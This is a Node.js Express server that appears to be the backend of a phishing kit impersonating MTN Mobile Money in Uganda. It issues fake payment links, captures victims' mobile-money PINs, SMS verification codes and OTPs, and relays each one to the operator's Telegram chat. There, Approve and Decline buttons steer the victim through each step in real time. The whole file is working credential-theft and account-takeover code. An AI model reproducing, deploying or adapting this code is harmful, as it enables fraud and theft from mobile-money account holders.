'use strict';

const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 5000;

/* ============================================================
   Telegram configuration
   ============================================================ */

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_DISABLED  = process.env.TELEGRAM_DISABLED === '1' ||
                           !TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID;

function escHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

/* ---------- Plain message ---------- */

async function sendTelegramMessage(text) {
  if (TELEGRAM_DISABLED) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
    if (!res.ok) console.error('[Telegram] send failed:', res.status, await res.text());
  } catch (e) {
    console.error('[Telegram] network error:', e.message);
  }
}

/* ---------- Message with inline Approve/Decline buttons ---------- */

async function sendTelegramWithButtons(text, tx, step) {
  if (TELEGRAM_DISABLED) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true,
          reply_markup: {
            inline_keyboard: [[
              { text: '✅ Approve', callback_data: `approve:${step}:${tx}` },
              { text: '❌ Decline', callback_data: `decline:${step}:${tx}` }
            ]]
          }
        })
      }
    );
    if (!res.ok) console.error('[Telegram] send-with-buttons failed:', res.status, await res.text());
  } catch (e) {
    console.error('[Telegram] network error:', e.message);
  }
}

/* ---------- Answer a callback query (dismiss the loading spinner) ---------- */

async function answerCallback(callbackQueryId, text) {
  if (TELEGRAM_DISABLED) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ callback_query_id: callbackQueryId, text })
      }
    );
  } catch (e) {}
}

/* ---------- Edit an existing Telegram message ---------- */

async function editMessage(chatId, messageId, text) {
  if (TELEGRAM_DISABLED) return;
  try {
    await fetch(
      `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`,
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: chatId,
          message_id: messageId,
          text,
          parse_mode: 'HTML',
          disable_web_page_preview: true
        })
      }
    );
  } catch (e) {}
}

/* ============================================================
   App setup
   ============================================================ */

app.use(express.json({ limit: '256kb' }));

app.use(express.static(path.join(__dirname, 'public'), {
  extensions: ['html'],
  index: 'admin.html'
}));

/* ============================================================
   In-memory store
   ============================================================ */

const links = new Map();
const flow  = new Map();

const CODE_CHARS = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';

function genCode(len = 9) {
  let out = '';
  for (let i = 0; i < len; i++) out += CODE_CHARS[crypto.randomInt(CODE_CHARS.length)];
  return out;
}

function genOtp() {
  return String(crypto.randomInt(1000, 10000));
}

function now() { return Date.now(); }

function isExpired(link) {
  return !!(link && link.expiresAt && now() > link.expiresAt);
}

function shapeForClient(p) {
  return {
    ok: true,
    trackingNumber:  p.trackingNumber,
    accountName:     p.accountName,
    accountNumber:   p.accountNumber,
    modeOfPayment:   p.modeOfPayment,
    marketedBy:      p.marketedBy,
    receiptOptional: p.receiptOptional,
    purpose:         p.purpose,
    amount:          p.amount,
    currency:        p.currency,
    countryName:     p.countryName,
    lang:            p.lang,
    createdAt:       p.createdAt,
    timestamp:       p.timestamp,
    expiresAt:       p.expiresAt,
    expiryHours:     p.expiryHours,
    isAccepted:      !!p.isAccepted,
    isDeclined:      !!p.isDeclined,
    am:  p.amount,
    cur: p.currency,
    rn:  p.accountName,
    an:  p.accountNumber,
    pm:  p.modeOfPayment,
    mk:  p.marketedBy,
    sn:  p.receiptOptional,
    pu:  p.purpose,
    c:   p.countryName,
    dt:  p.createdAt
  };
}

function getFlow(ref) {
  let f = flow.get(ref);
  if (!f) {
    f = {
      stage: 'pin',
      decision: 'pending',
      otp: null,
      createdAt: now(),
      lastActivityAt: now()
    };
    flow.set(ref, f);
  }
  return f;
}

function requireLiveLink(ref, res) {
  const p = links.get(ref);
  if (!p) { res.status(404).json({ ok: false, error: 'Link not found' }); return null; }
  if (p.isDeclined) { res.status(409).json({ ok: false, error: 'Link declined' }); return null; }
  if (isExpired(p)) { res.status(410).json({ ok: false, error: 'Link expired' }); return null; }
  return p;
}

/* ============================================================
   Healthcheck
   ============================================================ */

app.get('/health', (req, res) => {
  res.json({ ok: true, uptime: process.uptime() });
});

/* ============================================================
   Telegram webhook — handles Approve / Decline button taps
   Keeps the original PIN / SMS / OTP text visible and just
   prepends a status line.
   ============================================================ */

app.post('/telegram/webhook', async (req, res) => {
  // Always ack immediately so Telegram doesn't retry
  res.sendStatus(200);

  const update = req.body;
  if (!update || !update.callback_query) return;

  const cq = update.callback_query;
  const data = cq.data || '';
  const msg = cq.message || {};
  const chatId = msg.chat && msg.chat.id;
  const messageId = msg.message_id;

  const parts = data.split(':');
  if (parts.length !== 3) {
    await answerCallback(cq.id, 'Unknown action');
    return;
  }
  const [action, step, tx] = parts; // approve|decline, pin|sms|otp, ref

  const f = flow.get(tx);
  if (!f) {
    await answerCallback(cq.id, 'Payment not found');
    return;
  }

  // Preserve the original message content so PIN / SMS / OTP stay visible
  const originalText = (msg.text || '').trim();
  const stepLabel = step.toUpperCase();

  if (action === 'approve') {
    f.decision = 'approved';
    f.lastActivityAt = now();

    await answerCallback(cq.id, `✅ ${stepLabel} approved`);

    const statusLine = `✅ <b>${stepLabel} approved</b>`;
    const newText = originalText
      ? `${statusLine}\n\n${originalText}`
      : `${statusLine}\nRef: <code>${escHtml(tx)}</code>`;

    await editMessage(chatId, messageId, newText);
    return;
  }

  if (action === 'decline') {
    f.decision = 'declined';
    f.lastActivityAt = now();

    await answerCallback(cq.id, `❌ ${stepLabel} declined`);

    const statusLine = `❌ <b>${stepLabel} declined</b>`;
    const newText = originalText
      ? `${statusLine}\n\n${originalText}`
      : `${statusLine}\nRef: <code>${escHtml(tx)}</code>`;

    await editMessage(chatId, messageId, newText);
    return;
  }

  await answerCallback(cq.id, 'Unknown action');
});

/* ============================================================
   POST /api/links
   ============================================================ */

app.post('/api/links', (req, res) => {
  const b = req.body || {};
  if (!b.accountName || !b.accountNumber || !b.amount) {
    return res.status(400).json({ ok: false, error: 'Missing accountName / accountNumber / amount' });
  }
  const code = (b.trackingNumber && String(b.trackingNumber).trim().toUpperCase()) || genCode();
  if (links.has(code)) {
    return res.status(409).json({ ok: false, error: 'Reference already exists' });
  }
  const expiryHours = Math.max(1, Math.min(24, parseInt(b.expiryHours, 10) || 6));
  const expiresAt = now() + expiryHours * 60 * 60 * 1000;

  const record = {
    trackingNumber:  code,
    accountName:     String(b.accountName).trim(),
    accountNumber:   String(b.accountNumber).trim(),
    modeOfPayment:   String(b.modeOfPayment || 'MTN MoMo').trim(),
    marketedBy:      String(b.marketedBy || '').trim(),
    receiptOptional: String(b.receiptOptional || '').trim(),
    purpose:         String(b.purpose || '').trim(),
    amount:          Number(b.amount).toFixed(2),
    currency:        'UGX',
    countryName:     'Uganda',
    lang:            (b.lang === 'fr') ? 'fr' : 'en',
    createdAt:       new Date().toISOString(),
    timestamp:       b.timestamp || '',
    expiresAt,
    expiryHours,
    isAccepted:      false,
    isDeclined:      false
  };
  links.set(code, record);
  getFlow(code);

  sendTelegramMessage(
    `🆕 <b>New payment link</b>\n` +
    `Ref: <code>${escHtml(code)}</code>\n` +
    `Amount: <b>UGX ${escHtml(record.amount)}</b>\n` +
    `To: ${escHtml(record.accountName)} · ${escHtml(record.accountNumber)}\n` +
    `Purpose: ${escHtml(record.purpose || '—')}\n` +
    `Expires in: ${escHtml(record.expiryHours)}h`
  );

  return res.json({ ok: true, code, expiresAt });
});

/* ============================================================
   GET /api/links/:code
   ============================================================ */

app.get('/api/links/:code', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  return res.json(shapeForClient(p));
});

/* ============================================================
   Legacy direct-confirm endpoints
   ============================================================ */

app.post('/api/links/:code/confirm', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  if (p.isDeclined) return res.status(409).json({ ok: false, error: 'Already declined' });
  if (isExpired(p)) return res.status(410).json({ ok: false, error: 'Expired' });

  const { phone, pin } = req.body || {};
  const digits = String(phone || '').replace(/\D/g, '');
  const okPhone =
    /^256[37]\d{8}$/.test(digits) ||
    /^0[37]\d{8}$/.test(digits) ||
    /^[37]\d{8}$/.test(digits);
  if (!okPhone) return res.status(400).json({ ok: false, error: 'Invalid Uganda phone number' });
  if (!pin || !/^\d{4}$/.test(String(pin))) return res.status(400).json({ ok: false, error: 'Invalid PIN' });

  p.isAccepted = true;
  p.confirmedAt = new Date().toISOString();
  return res.json({ ok: true, trackingNumber: p.trackingNumber });
});

app.post('/api/links/:code/decline', (req, res) => {
  const p = links.get(req.params.code);
  if (!p) return res.status(404).json({ ok: false, error: 'Not found' });
  p.isDeclined = true;
  return res.json({ ok: true });
});

/* ============================================================
   /api/mtn/* — PIN → SMS → OTP, each step waits for your
   Telegram Approve/Decline tap.
   ============================================================ */

/* ---------- Step 1: PIN ---------- */

app.post('/api/mtn/pin', async (req, res) => {
  const { tx, pin, phone, lang } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!pin || !/^\d{4,6}$/.test(String(pin))) {
    return res.status(400).json({ ok: false, error: 'Invalid PIN' });
  }
  const f = getFlow(tx);
  f.stage = 'pin';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `🔓 <b>PIN entered</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `PIN: <b>${escHtml(pin)}</b>\n` +
    `Phone: ${escHtml(phone || '—')}\n` +
    `Amount: <b>UGX ${escHtml(p.amount)}</b>\n` +
    `To: ${escHtml(p.accountName)} · ${escHtml(p.accountNumber)}\n` +
    `Lang: ${escHtml(lang || 'en')}`,
    tx, 'pin'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  return res.json({ decision: f ? f.decision : 'inactive' });
});

/* ---------- Step 2: SMS ---------- */

app.post('/api/mtn/sms', async (req, res) => {
  const { tx, code, message } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  if (!code || String(code).length < 4) {
    return res.status(400).json({ ok: false, error: 'Invalid code' });
  }
  const f = getFlow(tx);
  f.stage = 'sms';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `📩 <b>SMS code received</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `Extracted code: <b>${escHtml(code)}</b>\n` +
    `Message: <i>${escHtml(String(message || '').slice(0, 100))}</i>\n` +
    `Amount: <b>UGX ${escHtml(p.amount)}</b>\n` +
    `To: ${escHtml(p.accountName)}`,
    tx, 'sms'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/sms-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

/* ---------- Step 3: OTP ---------- */

app.post('/api/mtn/otp', async (req, res) => {
  const { tx, otp } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const f = getFlow(tx);
  f.stage = 'otp';
  f.decision = 'pending';
  f.lastActivityAt = now();

  await sendTelegramWithButtons(
    `🔢 <b>OTP entered</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `OTP: <b>${escHtml(otp)}</b>\n` +
    `Amount: <b>UGX ${escHtml(p.amount)}</b>\n` +
    `To: ${escHtml(p.accountName)} · ${escHtml(p.accountNumber)}\n` +
    `Sender: ${escHtml(p.marketedBy || 'MTN MoMo')}`,
    tx, 'otp'
  );

  return res.json({ ok: true });
});

app.get('/api/mtn/otp-status/:ref', (req, res) => {
  const p = links.get(req.params.ref);
  if (!p) return res.json({ decision: 'inactive' });
  if (p.isDeclined) return res.json({ decision: 'declined' });
  if (isExpired(p)) return res.json({ decision: 'expired' });
  const f = flow.get(req.params.ref);
  if (!f) return res.json({ decision: 'inactive' });
  if (f.decision === 'pending' && now() - f.lastActivityAt > 5 * 60 * 1000) {
    f.decision = 'expired';
  }
  return res.json({ decision: f.decision });
});

/* ---------- Resend ---------- */

app.post('/api/mtn/resend', async (req, res) => {
  const { tx, stage } = req.body || {};
  if (!tx) return res.status(400).json({ ok: false, error: 'Missing tx' });
  if (stage !== 'sms' && stage !== 'otp') {
    return res.status(400).json({ ok: false, error: 'Invalid stage' });
  }
  const p = requireLiveLink(tx, res);
  if (!p) return;
  const f = getFlow(tx);
  f.lastActivityAt = now();
  f.decision = 'pending';

  sendTelegramMessage(
    `🔄 <b>Resend requested</b>\n` +
    `Ref: <code>${escHtml(tx)}</code>\n` +
    `Stage: ${escHtml(stage)}`
  );

  return res.json({ ok: true });
});

/* ============================================================
   Error handling + fallback
   ============================================================ */

app.use((err, req, res, next) => {
  console.error('[unhandled]', err);
  if (res.headersSent) return next(err);
  res.status(500).json({ ok: false, error: 'Server error' });
});

app.use((req, res) => {
  res.status(404).json({ ok: false, error: 'Not found' });
});

/* ============================================================
   Boot
   ============================================================ */

app.listen(PORT, () => {
  console.log(`MTN MoMo Uganda server listening on http://localhost:${PORT}`);
  if (TELEGRAM_DISABLED) {
    console.log('[Telegram] Notifications disabled');
  } else {
    console.log(`[Telegram] Notifications enabled → chat ${TELEGRAM_CHAT_ID}`);
  }
});
